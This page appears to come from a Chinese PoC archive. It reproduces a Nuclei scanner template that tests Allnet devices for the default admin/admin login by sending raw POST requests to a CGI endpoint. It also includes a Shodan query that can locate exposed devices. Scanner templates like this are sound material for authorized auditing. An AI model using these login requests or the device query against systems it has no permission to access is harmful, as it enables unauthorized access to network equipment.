---
title: 'allnet-default-login: Allnet - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: allnet
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/allnet/allnet-default-login.yaml
biupoc_url: https://poc.biu.life/ti/gTGY4AXPs5eKxN7TPpN4guJXRDyiHNfOBtzaAQgwsSEWZ6bE8-WfHFZNwmOIrDKicsBEg2DhXdDXOQ
references:
- https://router-network.com/allnet-router-login
- https://modemly.com/login-to-Allnet
- https://router-network.com/allnet/allnet
- https://www.routerdefaults.org/allnet/all-wr02400n
- https://www.allnet.de/ftp-downloads/allnet/wireless/all-wap0358n/ALL-WAP0358N_QIG_EN.pdf
- https://www.hardreset.info/devices/allnet/allnet-all0239-3g/faq/default-login/default-login/
- https://portforward.com/allnet/passwords/
- https://www.routerpasswords.com/router-password/allnet/
- https://www.routerdefaults.org/allnet
- https://accesschecker.net/en/brand/allnet
---

# allnet-default-login: Allnet - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gTGY4AXPs5eKxN7TPpN4guJXRDyiHNfOBtzaAQgwsSEWZ6bE8-WfHFZNwmOIrDKicsBEg2DhXdDXOQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：allnet
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Allnet contains a default login vulnerability. Default admin login password 'admin' was found.

## PoC

```yaml
id: allnet-default-login

info:
  name: Allnet - Default Login
  author: ritikchaddha
  severity: high
  description: |
    Allnet contains a default login vulnerability. Default admin login password 'admin' was found.
  metadata:
    verified: true
    max-request: 2
    shodan-query: http.favicon.hash:-121681558
  tags: default-login,allnet,vuln

http:
  - raw:
      - |
        POST /cgi-bin/dispatcher.cgi?cmd=1 HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{username}}&password={{password}}&login=1

      - |
        POST /cgi-bin/dispatcher.cgi?cmd=3 HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{username}}&password={{password}}&login=1

    stop-at-first-match: true
    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '>LOGOUT</a>'
          - 'REBOOT</a>'
        condition: and

      - type: status
        status:
          - 200
# digest: 490a00463044022025bcd348ea4055d981dafc0c14e3b965c1acaa75b2f6ec6ac360bebb20c338ad022078b1e61c59914fe2d29c6ccf41e85af4f5e06bbfe8557462fbdeec8fc42e80b9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_allnet-default-login-allnet-default-login.yaml`](../../pocs/2025/2025_allnet-default-login-allnet-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/allnet/allnet-default-login.yaml
- https://router-network.com/allnet-router-login
- https://modemly.com/login-to-Allnet
- https://router-network.com/allnet/allnet
- https://www.routerdefaults.org/allnet/all-wr02400n
- https://www.allnet.de/ftp-downloads/allnet/wireless/all-wap0358n/ALL-WAP0358N_QIG_EN.pdf
- https://www.hardreset.info/devices/allnet/allnet-all0239-3g/faq/default-login/default-login/
- https://portforward.com/allnet/passwords/
- https://www.routerpasswords.com/router-password/allnet/
- https://www.routerdefaults.org/allnet
- https://accesschecker.net/en/brand/allnet
